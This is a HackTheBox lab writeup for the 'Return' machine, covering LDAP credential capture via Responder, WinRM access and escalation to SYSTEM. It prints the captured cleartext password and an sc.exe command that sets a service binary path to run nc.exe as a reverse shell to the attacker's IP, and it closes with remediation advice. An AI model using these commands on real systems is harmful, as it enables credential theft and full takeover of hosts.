# Return — HackTheBox Writeup

**Platform:** HackTheBox | **Difficulty:** Easy | **Target IP:** 10.129.166.207 | **Attacker IP:** 10.10.15.130

## Machine info

![Return machine card](images/01-machine-card.png)

## Summary

**Return** is a HackTheBox machine built around a web-based printer administration panel that discloses Active Directory credentials when its configured LDAP server address is redirected to an attacker-controlled host. The captured svc-printer account was a member of the Server Operators group, which allowed a locally installed Windows service to be reconfigured and used to run a reverse shell under the SYSTEM account.

**Attack chain:** LDAP Credential Capture via Responder → Remote Access via WinRM → VMTools Hijack via Server Operators → SYSTEM

## 1. Reconnaissance

Reconnaissance began with a TCP port scan.

```
nmap -sS -sV -sC -oN scan.txt 10.129.166.207

PORT     STATE SERVICE       VERSION
53/tcp   open  domain        Simple DNS Plus
80/tcp   open  http          Microsoft IIS httpd 10.0
|_http-title: HTB Printer Admin Panel
| http-methods: 
|_  Potentially risky methods: TRACE
|_http-server-header: Microsoft-IIS/10.0
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-12-31 21:35:35Z)
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: return.local, Site: Default-First-Site-Name)
445/tcp  open  microsoft-ds?
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp  open  tcpwrapped
3268/tcp open  ldap          Microsoft Windows Active Directory LDAP (Domain: return.local, Site: Default-First-Site-Name)
3269/tcp open  tcpwrapped
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
Service Info: Host: PRINTER; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
|_clock-skew: 17m54s
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled and required
| smb2-time: 
|   date: 2026-12-31T21:35:40
|_  start_date: N/A
```

The scan found a Windows domain controller for `return.local` exposing Kerberos, LDAP and SMB alongside an IIS web application named `HTB Printer Admin Panel`.

## 2. LDAP Credential Capture via Responder

Port 80 hosted the `HTB Printer Admin Panel` web application.

![HTB Printer Admin Panel homepage](images/02-printer-panel.png)

Its Settings page exposed the application's LDAP connection details, including Server Address, Server Port, Username and Password fields bound to the `svc-printer` service account.

![LDAP settings showing the original server address](images/03-ldap-settings-original.png)

The Server Address field accepted arbitrary input, so it was changed to the attacker's IP address, redirecting the application's LDAP authentication check to a listener under attacker control.

![LDAP settings redirected to the attacker IP](images/04-ldap-settings-attacker-ip.png)

A Responder listener was started on the corresponding interface to capture the resulting authentication attempt.

```
sudo responder -I tun0

[LDAP] Cleartext Client   : 10.129.166.207
[LDAP] Cleartext Username : return\svc-printer
[LDAP] Cleartext Password : 1edFg43012!!
```

The panel submitted the `svc-printer` service account credentials to the LDAP listener in cleartext, yielding valid domain authentication for `return.local`.

## 3. Remote Access via WinRM

The captured credentials were verified against the WinRM service before establishing an interactive session.

```
nxc winrm 10.129.166.207 -u svc-printer -p '1edFg43012!!'

WINRM       10.129.166.207  5985   PRINTER          [*] Windows 10 / Server 2019 Build 17763 (name:PRINTER) (domain:return.local) 
WINRM       10.129.166.207  5985   PRINTER          [+] return.local\svc-printer:1edFg43012!! (Pwn3d!)
```

An interactive shell was opened with Evil-WinRM using the same credentials.

![Interactive shell opened via Evil-WinRM](images/05-evilwinrm-session.png)

The target file on the user's desktop was read directly.

![User target file](images/06-user-flag.png)

## 4. Privilege Escalation via VMTools Hijack

A privilege check on the session showed several enabled Windows privileges, so local group membership was reviewed as an additional escalation path.

```
*Evil-WinRM* PS C:\Users\svc-printer\Desktop> whoami /priv

PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                         State
============================= =================================== =======
SeMachineAccountPrivilege     Add workstations to domain          Enabled
SeLoadDriverPrivilege         Load and unload device drivers      Enabled
SeSystemtimePrivilege         Change the system time              Enabled
SeBackupPrivilege             Back up files and directories       Enabled
SeRestorePrivilege            Restore files and directories       Enabled
SeShutdownPrivilege           Shut down the system                Enabled
SeChangeNotifyPrivilege       Bypass traverse checking            Enabled
SeRemoteShutdownPrivilege     Force shutdown from a remote system Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set      Enabled
SeTimeZonePrivilege           Change the time zone                Enabled
```

The `svc-printer` account was found to belong to the `Server Operators` group, which grants rights to reconfigure and control local Windows services.

```
*Evil-WinRM* PS C:\Users\svc-printer\Desktop> net user svc-printer

User name                    svc-printer
Full Name                    SVCPrinter
Comment                      Service Account for Printer
User's comment
Country/region code          000 (System Default)
Account active               Yes
Account expires              Never

Password last set            5/26/2021 12:15:13 AM
Password expires             Never
Password changeable          5/27/2021 12:15:13 AM
Password required            Yes
User may change password     Yes

Workstations allowed         All
Logon script
User profile
Home directory
Last logon                   5/26/2021 12:39:29 AM

Logon hours allowed          All

Local Group Memberships      *Print Operators      *Remote Management Use
                             *Server Operators
Global Group memberships     *Domain Users
The command completed successfully.
```

A review of locally running services was performed to identify one usable for a binary hijack through that group's service-control rights.

```
*Evil-WinRM* PS C:\Users\svc-printer\Desktop> services

Path                                                                                                                 Privileges Service          
----                                                                                                                 ---------- -------          
C:\Windows\ADWS\Microsoft.ActiveDirectory.WebServices.exe                                                                  True ADWS             
\??\C:\ProgramData\Microsoft\Windows Defender\Definition Updates\{5533AFC7-64B3-4F6E-B453-E35320B35716}\MpKslDrv.sys       True MpKslceeb2796    
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\SMSvcHost.exe                                                              True NetTcpPortSharing
C:\Windows\SysWow64\perfhost.exe                                                                                           True PerfHost         
"C:\Program Files\Windows Defender Advanced Threat Protection\MsSense.exe"                                                False Sense            
C:\Windows\servicing\TrustedInstaller.exe                                                                                 False TrustedInstaller 
"C:\Program Files\VMware\VMware Tools\VMware VGAuth\VGAuthService.exe"                                                     True VGAuthService    
"C:\Program Files\VMware\VMware Tools\vmtoolsd.exe"                                                                        True VMTools          
"C:\ProgramData\Microsoft\Windows Defender\platform\4.18.2104.14-0\NisSrv.exe"                                             True WdNisSvc         
"C:\ProgramData\Microsoft\Windows Defender\platform\4.18.2104.14-0\MsMpEng.exe"                                            True WinDefend        
"C:\Program Files\Windows Media Player\wmpnetwk.exe"                                                                      False WMPNetworkSvc   
```

The `VMTools` service was reported as configurable by the current session, so `nc.exe` was uploaded to the target to serve as its hijacked payload.

```
*Evil-WinRM* PS C:\Users\svc-printer\Desktop> upload nc.exe

Info: Uploading /home/kaskamilla/HTB/nc.exe to C:\Users\svc-printer\Desktop\nc.exe

Data: 79188 bytes of 79188 bytes copied
Info: Upload successful
```

The `VMTools` binary path was reconfigured to launch `nc.exe` as a reverse shell.

```
*Evil-WinRM* PS C:\Users\svc-printer\Desktop> sc.exe config VMTools binPath="C:\Users\svc-printer\Desktop\nc.exe -e cmd.exe 10.10.15.130 4444"

[SC] ChangeServiceConfig SUCCESS
```

The service was then restarted to execute the newly configured binary path.

```
*Evil-WinRM* PS C:\Users\svc-printer\Desktop> sc.exe stop VMTools

SERVICE_NAME: VMTools
        TYPE               : 10  WIN32_OWN_PROCESS
        STATE              : 1  STOPPED
        WIN32_EXIT_CODE    : 0  (0x0)
        SERVICE_EXIT_CODE  : 0  (0x0)
        CHECKPOINT         : 0x0
        WAIT_HINT          : 0x0
```

Starting it again triggered execution of `nc.exe`:

```
*Evil-WinRM* PS C:\Users\svc-printer\Desktop> sc.exe start VMTools
```

A listener caught the resulting connection, confirming code execution under the `VMTools` service context.

![Reverse shell opened via VMTools hijack](images/07-system-shell.png)

SYSTEM privileges were confirmed directly:

```
C:\Windows\system32>whoami

nt authority\system
```

The target file on the Administrator's desktop was then read.

![Root target file](images/08-root-flag.png)

## Root Cause & Remediation

| Issue | Fix |
|---|---|
| The `HTB Printer Admin Panel` accepted an arbitrary LDAP `Server Address` and submitted the configured credentials to it in cleartext, allowing redirection to an attacker-controlled listener | Restrict the LDAP server address to a validated allow-list and enforce LDAPS for all bind operations |
| The `svc-printer` service account belonged to the `Server Operators` group, granting it rights to reconfigure and restart local Windows services | Remove the service account from privileged built-in groups and grant only the specific service permissions it requires |
